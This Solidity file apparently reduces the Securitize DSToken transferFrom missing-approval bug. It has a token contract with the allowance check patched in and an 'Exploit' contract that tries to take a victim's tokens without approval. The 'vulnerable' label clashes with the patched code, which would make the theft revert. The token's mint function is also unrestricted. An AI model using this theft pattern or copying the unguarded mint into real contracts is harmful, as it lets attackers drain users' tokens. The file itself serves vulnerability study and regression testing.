// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

/* Securitize DSToken rebasing — a transferFrom caller needs no approval (#64373).
   This is a local reduction of StandardToken::transferFrom. */
contract StandardToken {
    mapping(address => uint256) public balanceOf;
    mapping(address => mapping(address => uint256)) public allowance;

    function issueTokens(address investor, uint256 amount) external { balanceOf[investor] += amount; }
    function approve(address spender, uint256 amount) external returns (bool) {
        allowance[msg.sender][spender] = amount;
        return true;
    }
    function _transfer(address from, address to, uint256 value) internal {
        balanceOf[from] -= value;
        balanceOf[to] += value;
    }

    // Patched as in Securitize commit aefb895: the spender's allowance is checked and decremented first.
    function transferFrom(address _from, address _to, uint256 _value) external returns (bool) {
        require(_value <= allowance[_from][msg.sender], "Not enough allowance"); // FIX: enforce the spending approval
        allowance[_from][msg.sender] -= _value; // FIX: consume it
        _transfer(_from, _to, _value);
        return true;
    }
}

contract Exploit {
    StandardToken public dsToken; // CREATE nonce 1 (vulnerable)
    address public constant VICTIM = address(0xBEEF);
    uint256 public constant STOLEN = 100;

    constructor() { dsToken = new StandardToken(); }

    function run() external {
        dsToken.issueTokens(VICTIM, 500);
        require(dsToken.allowance(VICTIM, address(this)) == 0, "victim unexpectedly approved");
        dsToken.transferFrom(VICTIM, address(this), STOLEN);
        require(dsToken.balanceOf(address(this)) == STOLEN, "theft failed");
        require(dsToken.balanceOf(VICTIM) == 400, "victim loss not shown");
    }
}
